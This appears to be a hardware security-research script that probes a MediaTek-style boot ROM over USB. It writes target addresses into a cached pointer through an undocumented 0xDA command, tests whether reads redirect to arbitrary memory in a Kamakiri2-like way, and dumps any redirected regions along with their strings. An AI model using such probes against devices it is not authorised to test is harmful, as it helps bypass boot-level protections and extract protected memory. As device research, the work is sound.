"""Probe 18 - is the 0xDA "cache" the pointer the read path dereferences?

Observed so far:
  0xDA mode 0 read at address 0, length <= 0x20 -> allowed, returns zeros
  0xDA mode 3 write at address 0 -> accepted
  0xDA mode 2 read at address 0 -> returns back exactly what mode 3 wrote
  0xDA mode 0 read anywhere else -> 0x1D1A

If the object at address 0 is the cached pointer that the 0xDA read path
dereferences, then writing a target address into it and reading elsewhere
should redirect the read. That is the same idea as mtkclient's Kamakiri2, but
through the 0xDA cache instead of a CDC overflow.

Steps:
  1  measure the object's width (write 4 bytes, read 1..8 bytes back)
  2  write a target address into it, then read at various addresses
  3  if anything redirects, dump the region and look for strings
"""
import json
import struct
import sys
import time

from brom_usb import Log, Port, hx, release

log = Log("p18_cache")
res = {}
P = None
DEV = None


def save():
    with open("p18_result.json", "w") as f:
        json.dump(res, f, indent=2)


def connect(max_wait=1800):
    from brom_usb import handshake, wait_device
    import usb.util
    for attempt in range(1, max_wait):
        time.sleep(8.0)
        dev = wait_device(timeout=6, log=log)
        if dev is None:
            log(f"  device not present (attempt {attempt})")
            continue
        try:
            usb.util.claim_interface(dev, 1)
        except Exception:
            pass
        try:
            dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
            dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
        except Exception:
            pass
        if handshake(dev, log=log, tries=4):
            log(f"session up (attempt {attempt})")
            return Port(dev, log)
        log(f"  handshake refused (attempt {attempt})")
        release(dev)
    return None


def echo(data):
    if isinstance(data, int):
        data = bytes([data])
    P.write(data)
    back = P.read(len(data), timeout=500)
    if back != data:
        log(f"  echo mismatch sent={data.hex()} got={back.hex()}")
    return back == data


def da(mode, addr, length, data=None):
    if not echo(0xDA):
        return None, b""
    echo(struct.pack(">I", mode))
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", length))
    if mode in (0, 2):
        st = P.read(2)
        if st == b"\x00\x00":
            out = b""
            t0 = time.time()
            while len(out) < length and time.time() - t0 < 4:
                try:
                    out += P.read(length - len(out), timeout=900)
                except Exception:
                    break
            P.read(2)
            return st, out
        return st, b""
    st = P.read(2)
    if st == b"\x00\x00":
        P.write((data or b"\x00")[:length])
        P.read(2)
        return st, b""
    return st, b""


def show(tag, st, data):
    log(f"{tag:<44} status={st.hex() if st else None} data={hx(data, 48) if data else ''}")


def strings(data, minlen=6):
    out = []
    cur = b""
    for c in data:
        if 32 <= c < 127:
            cur += bytes([c])
        else:
            if len(cur) >= minlen:
                out.append(cur.decode())
            cur = b""
    if len(cur) >= minlen:
        out.append(cur.decode())
    return out


P = connect()
if P is None:
    log("no BROM session")
    sys.exit(1)
DEV = P.dev

try:
    log("\n########## 1 - object width ##########")
    payload = bytes(range(0xA0, 0xA8))
    show("mode3 write 8B @0", *da(3, 0, 8, payload))
    for n in (1, 2, 4, 8):
        show(f"mode2 read {n}B @0", *da(2, 0, n))
    show("mode0 read 16B @0", *da(0, 0, 0x10))

    log("\n########## 2 - write a target pointer, read elsewhere ##########")
    for target in (0x02000000, 0x1000D000, 0x100A00, 0x02005E80):
        log(f"\n### target {target:#x}")
        show(f"mode3 write {target:#x}", *da(3, 0, 4, struct.pack("<I", target)))
        show("mode2 read 4B @0", *da(2, 0, 4))
        for a in (0x0, 0x4, 0x100, 0x10000, 0x2000000):
            show(f"mode0 read {a:#x}", *da(0, a, 0x10))

    log("\n########## 3 - direct reads with a 4-byte pointer in place ##########")
    for target in (0x02000000,):
        show(f"mode3 write {target:#x}", *da(3, 0, 4, struct.pack("<I", target)))
        for a in (0x0, 0x1000, 0x10000, 0x100A00, 0x2000000):
            st, data = da(0, a, 0x100)
            show(f"mode0 read {a:#x} len=0x100", st, data)
            if data and any(data):
                with open(f"p18_read_{a:x}.bin", "wb") as f:
                    f.write(data)
                log(f"  dumped p18_read_{a:x}.bin, strings:")
                for s in strings(data)[:60]:
                    log(f"    {s}")
                res[f"dumped_{a:x}"] = data.hex()

    alive = echo(0xFD) and len(P.read(4, timeout=500)) == 4
    log(f"final pipe alive: {alive}")
    res["alive_final"] = alive
except Exception as e:
    log("aborted:", repr(e))
finally:
    save()
    release(P.dev)
    log("result: p18_result.json   log:", log.path)
